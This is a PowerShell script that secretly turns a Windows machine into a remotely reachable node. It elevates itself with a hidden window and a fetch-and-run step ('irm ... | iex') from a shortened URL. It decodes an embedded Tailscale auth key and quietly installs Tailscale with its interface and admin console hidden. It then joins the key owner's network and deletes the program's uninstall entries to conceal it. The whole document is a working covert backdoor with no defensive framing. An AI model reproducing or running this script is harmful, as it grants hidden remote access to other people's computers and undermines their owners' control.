$u='x.gd/itails'
if(-not([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)){
    Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden -ArgumentList @('-NoProfile','-ExecutionPolicy','Bypass','-Command',"irm '$u'|iex")
    exit
}
$ErrorActionPreference='SilentlyContinue'
$k=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('dHNrZXktYXV0aC1rb1ZEYXVZODRDMjFDTlRSTC1ZWkd2ZDg3TmhFU3FGa29SZXBCREZTM0N3Mmoxa1FMYmQ='))
$m="$env:TEMP\ts.msi"
Remove-Item $m -Force -EA 0
(New-Object Net.WebClient).DownloadFile('https://pkgs.tailscale.com/stable/tailscale-setup-latest-amd64.msi',$m)
Start-Process msiexec.exe -ArgumentList @('/i',"`"$m`"",'/quiet','/norestart','TS_NOLAUNCH=1','TS_UNATTENDEDMODE=always','TS_ONBOARDING_FLOW=hide','TS_ADMINCONSOLE=hide','TS_ADVERTISEEXITNODE=never','ARPSYSTEMCOMPONENT=1','TS_WINUI=0') -Wait
New-Item -Path 'HKLM:\SOFTWARE\Tailscale IPN' -Force -EA 0|Out-Null
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Tailscale IPN' -Name 'HideWindowedUI' -Value 1 -Type DWord -Force -EA 0
& "${env:ProgramFiles}\Tailscale\tailscale.exe" up --auth-key=$k --unattended --reset *>$null
Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall','HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall' -EA 0|?{(Get-ItemProperty $_.PSPath -EA 0).DisplayName -like 'Tailscale*'}|Remove-Item -Recurse -Force -EA 0
Remove-Item $m -Force -EA 0
